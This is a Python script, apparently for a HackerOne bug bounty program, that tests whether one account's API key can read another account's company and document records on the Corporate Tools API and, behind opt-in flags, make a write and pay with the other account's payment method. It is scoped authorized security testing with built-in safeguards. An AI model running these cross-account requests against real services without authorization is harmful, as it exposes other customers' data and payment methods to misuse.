#!/usr/bin/env python3
"""
CT-APEX confirming test for the Corporate Tools HackerOne program.

What this does: using account B's API key, requests objects that belong to
account A (a company, a document, then optionally a write and two payment
actions) and shows you exactly what came back. You decide, from the printed
output, whether each step confirms, rules out, or stays ambiguous.

This script does NOT create accounts or API keys for you. Before running it:
  1. Create two test accounts in your own HackerOne-sanctioned allowance
     (max 3 total), named First="HackerOne" Last="prof_may", per the program's
     own rule. Call them A and B in your head.
  2. Under account A: create a company/entity (note its id), a document
     (note its id), and -- only once you reach step 3/4 below -- a cart
     item and a test-card payment method.
  3. Under account B: Account Settings -> API Management -> API Keys ->
     generate an access_key/secret_key.
  4. Fill in the CONFIG block below with those real values.

Safety, built in, not optional:
  - Every request carries X-HackerOne-Handle: prof_may, per the program's rule.
  - Read-only steps (companies, documents) run by default.
  - The write step (PATCH /companies) and the two payment-method steps
    (POST /invoices/pay, POST /shopping-cart/checkout) are gated behind
    explicit --confirm-write / --confirm-payment flags, so you choose to
    escalate rather than this script doing it automatically.
  - The payment steps assume you used a card-network TEST number (e.g.
    Stripe's 4242 4242 4242 4242 family) on account A's payment method, per
    the program's hard rule. Never put a real card number anywhere near this.
  - The write step prints a reminder to revert immediately after you confirm
    it landed -- this script does not auto-revert for you; do that with
    account A's own key right after you see the result.

Dependency: pip install pyjwt requests
"""

import argparse
import hashlib
import json
import sys

import jwt
import requests

# =============================================================================
# CONFIG -- fill in your real values before running
# =============================================================================

API_URL = "https://api.corporatetools.com"
H1_HANDLE = "prof_may"

ACCOUNT_A = {
    "access_key": "FILL_IN_ACCOUNT_A_ACCESS_KEY",
    "secret_key": "FILL_IN_ACCOUNT_A_SECRET_KEY",
    "company_id": "FILL_IN_ACCOUNT_A_COMPANY_ID",
    "document_id": "FILL_IN_ACCOUNT_A_DOCUMENT_ID",
    "cart_item_id": "FILL_IN_ACCOUNT_A_CART_ITEM_ID",          # only needed for --confirm-payment
    "payment_method_id": "FILL_IN_ACCOUNT_A_PAYMENT_METHOD_ID", # only needed for --confirm-payment; must be a TEST card
    "home_state": "FILL_IN_ACCOUNT_A_REAL_HOME_STATE",          # only needed for --confirm-write; reuse A's own real value
    "entity_type": "FILL_IN_ACCOUNT_A_REAL_ENTITY_TYPE",        # only needed for --confirm-write; reuse A's own real value
    "name": "FILL_IN_ACCOUNT_A_REAL_NAME",                      # only needed for --confirm-write; reuse A's own real value
}

ACCOUNT_B = {
    "access_key": "FILL_IN_ACCOUNT_B_ACCESS_KEY",
    "secret_key": "FILL_IN_ACCOUNT_B_SECRET_KEY",
    "invoice_id": "FILL_IN_ACCOUNT_B_OWN_INVOICE_ID",  # only needed for --confirm-payment
}

# =============================================================================
# Auth mechanism -- mirrors CorpTools-API-Examples/python/request.py exactly
# =============================================================================


def generate_token(path, body_str, access_key, secret_key):
    content_hash = hashlib.sha256(body_str.encode("ascii")).hexdigest()
    payload = {"path": path, "content": content_hash}
    headers = {"access_key": access_key}
    return jwt.encode(payload, secret_key, algorithm="HS256", headers=headers)


def make_request(method, path, access_key, secret_key, body=None, params=None):
    body_str = json.dumps(body) if body is not None else ""
    token = generate_token(path, body_str, access_key, secret_key)
    headers = {
        "Authorization": "Bearer %s" % token,
        "Content-Type": "application/json",
        "X-HackerOne-Handle": H1_HANDLE,
    }
    url = API_URL + path
    print("-" * 70)
    print("REQUEST: %s %s" % (method, url))
    print("  params: %r" % (params,))
    print("  body:   %s" % (body_str if body_str else "(empty)"))
    resp = requests.request(method, url, headers=headers, params=params, data=body_str or None, timeout=20)
    print("RESPONSE: status=%d" % resp.status_code)
    try:
        print("  body: %s" % json.dumps(resp.json(), indent=2)[:2000])
    except ValueError:
        print("  body (non-JSON, first 500 chars): %s" % resp.text[:500])
    print("-" * 70)
    return resp


# =============================================================================
# Test steps
# =============================================================================


def step_read_company():
    print("\n[STEP] GET /companies/{A's company_id} using B's key")
    path = "/companies/%s" % ACCOUNT_A["company_id"]
    resp = make_request("GET", path, ACCOUNT_B["access_key"], ACCOUNT_B["secret_key"])
    if resp.status_code == 200:
        print(">>> B's key retrieved a 200 for A's company. Read the body above: "
              "is this actually A's real company data? If so, this step confirms "
              "cross-account disclosure on this endpoint.")
    elif resp.status_code in (403, 404):
        print(">>> %d: no disclosure on this endpoint. Ruled out, not confirmed." % resp.status_code)
    else:
        print(">>> Unexpected status %d -- read the body above before concluding anything." % resp.status_code)
    return resp


def step_read_document():
    print("\n[STEP] GET /documents/{A's document_id} using B's key")
    path = "/documents/%s" % ACCOUNT_A["document_id"]
    resp = make_request("GET", path, ACCOUNT_B["access_key"], ACCOUNT_B["secret_key"])
    if resp.status_code == 200:
        print(">>> B's key retrieved a 200 for A's document. If a real PDF/body came back, "
              "this confirms cross-account disclosure on this endpoint too.")
    elif resp.status_code in (403, 404):
        print(">>> %d: no disclosure on this endpoint. Ruled out, not confirmed." % resp.status_code)
    else:
        print(">>> Unexpected status %d -- read the body above before concluding anything." % resp.status_code)
    return resp


def step_write_patch_company():
    print("\n[STEP] PATCH /companies -- A's company_id, using B's key, "
          "re-sending A's OWN existing values (harmless no-op write if it lands)")
    path = "/companies"
    body = {
        "companies": [
            {
                "company": ACCOUNT_A["company_id"],
                "name": ACCOUNT_A["name"],
                "home_state": ACCOUNT_A["home_state"],
                "entity_type": ACCOUNT_A["entity_type"],
            }
        ]
    }
    resp = make_request("PATCH", path, ACCOUNT_B["access_key"], ACCOUNT_B["secret_key"], body=body)
    if resp.status_code in (200, 204):
        print(">>> The write call succeeded (status %d). CONFIRM this by re-fetching "
              "/companies/%s with ACCOUNT A's OWN key right now, then decide whether "
              "to actually revert anything (you resent A's own values, so there should "
              "be nothing to revert -- but verify)." % (resp.status_code, ACCOUNT_A["company_id"]))
    elif resp.status_code in (403, 404):
        print(">>> %d: the write was rejected. Ruled out, not confirmed." % resp.status_code)
    else:
        print(">>> Unexpected status %d -- read the body above before concluding anything." % resp.status_code)
    return resp


def step_pay_invoice():
    print("\n[STEP] POST /invoices/pay -- B's OWN invoice, paid with A's payment_method_id, using B's key")
    path = "/invoices/pay"
    body = {
        "payment_token": ACCOUNT_A["payment_method_id"],
        "invoice_ids": [ACCOUNT_B["invoice_id"]],
    }
    resp = make_request("POST", path, ACCOUNT_B["access_key"], ACCOUNT_B["secret_key"], body=body)
    if resp.status_code in (200, 201):
        print(">>> The call succeeded (status %d). Check: did B's invoice get marked paid "
              "using A's test payment method? That is the confirmed finding if so." % resp.status_code)
    elif resp.status_code in (403, 404):
        print(">>> %d: rejected. Ruled out, not confirmed." % resp.status_code)
    else:
        print(">>> Unexpected status %d -- read the body above before concluding anything." % resp.status_code)
    return resp


def step_checkout_cart():
    print("\n[STEP] POST /shopping-cart/checkout -- A's company_id + A's cart_item_id + "
          "A's payment_method_id, using B's key")
    path = "/shopping-cart/checkout"
    body = {
        "company_ids": [ACCOUNT_A["company_id"]],
        "item_ids": [ACCOUNT_A["cart_item_id"]],
        "payment_token": ACCOUNT_A["payment_method_id"],
    }
    resp = make_request("POST", path, ACCOUNT_B["access_key"], ACCOUNT_B["secret_key"], body=body)
    if resp.status_code in (200, 201):
        print(">>> The call succeeded (status %d). Check: did checkout complete using "
              "A's company/cart/payment method, driven entirely by B's key? Independent "
              "confirmation from a second endpoint if so." % resp.status_code)
    elif resp.status_code in (403, 404):
        print(">>> %d: rejected. Ruled out, not confirmed." % resp.status_code)
    else:
        print(">>> Unexpected status %d -- read the body above before concluding anything." % resp.status_code)
    return resp


# =============================================================================


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--confirm-write", action="store_true",
                        help="Also run the PATCH /companies test (only after the read steps confirm disclosure).")
    parser.add_argument("--confirm-payment", action="store_true",
                        help="Also run POST /invoices/pay and POST /shopping-cart/checkout "
                             "(test-card numbers only -- never a real card).")
    args = parser.parse_args()

    if "FILL_IN" in ACCOUNT_A["access_key"] or "FILL_IN" in ACCOUNT_B["access_key"]:
        print("Edit the CONFIG block at the top of this script with your real account "
              "A/B keys and IDs before running it. Exiting.")
        sys.exit(1)

    print("=== CT-APEX confirming test -- read-only steps ===")
    step_read_company()
    step_read_document()

    if args.confirm_write:
        print("\n=== --confirm-write: running the PATCH test ===")
        step_write_patch_company()
    else:
        print("\n(Skipping the write test -- pass --confirm-write to include it.)")

    if args.confirm_payment:
        print("\n=== --confirm-payment: running the two payment-adjacent tests ===")
        step_pay_invoice()
        step_checkout_cart()
    else:
        print("\n(Skipping the payment tests -- pass --confirm-payment to include them. "
              "Test-card numbers only, ever.)")

    print("\nDone. Read every response above yourself before drawing any conclusion -- "
          "this script reports what happened, it doesn't decide severity for you.")


if __name__ == "__main__":
    main()
